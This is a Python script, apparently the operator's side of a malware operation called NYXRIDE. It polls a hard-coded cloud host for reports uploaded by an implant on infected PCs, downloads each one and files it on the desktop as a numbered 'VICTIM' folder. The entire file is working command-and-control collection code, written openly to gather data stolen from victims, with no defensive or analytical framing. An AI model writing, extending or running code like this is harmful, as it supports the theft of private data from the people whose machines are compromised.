#!/usr/bin/env python3
r"""Watch the NYXRIDE cloud for new reports and write VICTIM n folders to the desktop.

Usage: python watch_victims.py [--cloud https://nyxride.onrender.com] [--once]
Run it on the host, leave it open. Every report the implant uploads (from any real PC or VM)
appears on the desktop as NYXRIDE VICTIMS\VICTIM 1, VICTIM 2, ...
"""
import argparse, json, sys, time, urllib.request
from pathlib import Path

import victimize

BASE = Path(__file__).resolve().parent


def get(url, timeout=20):
    req = urllib.request.Request(url, headers={"User-Agent": "nyx-victims/3.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read()


def poll(cloud, seen, root, local_dir):
    try:
        listing = json.loads(get(cloud.rstrip("/") + "/api/reports").decode())["reports"]
    except Exception as e:
        print(f"[!] cloud unreachable: {e}", flush=True)
        return
    for item in listing:
        name = item["name"]
        if name in seen:
            continue
        try:
            raw = get(cloud.rstrip("/") + f"/api/reports/{name}")
        except Exception as e:
            print(f"[!] download {name} failed: {e}", flush=True)
            continue
        local_dir.mkdir(parents=True, exist_ok=True)
        path = local_dir / name
        path.write_bytes(raw)
        folder = victimize.render(path, root)
        seen.add(name)
        print(f"[+] {name} ({len(raw)} bytes) -> {folder}", flush=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cloud", default="https://nyxride.onrender.com")
    ap.add_argument("--interval", type=float, default=5.0)
    ap.add_argument("--once", action="store_true")
    ap.add_argument("--root", default=None, help="victims folder (default Desktop\\NYXRIDE VICTIMS)")
    a = ap.parse_args()
    root = Path(a.root) if a.root else None
    local_dir = BASE / "reports"
    seen = {p.name for p in local_dir.glob("*.json")} if local_dir.is_dir() else set()
    print(f"[*] watching {a.cloud} every {a.interval}s -> {(root or victimize.DEFAULT_ROOT)}", flush=True)
    while True:
        poll(a.cloud, seen, root, local_dir)
        if a.once:
            return 0
        time.sleep(a.interval)


if __name__ == "__main__":
    raise SystemExit(main())
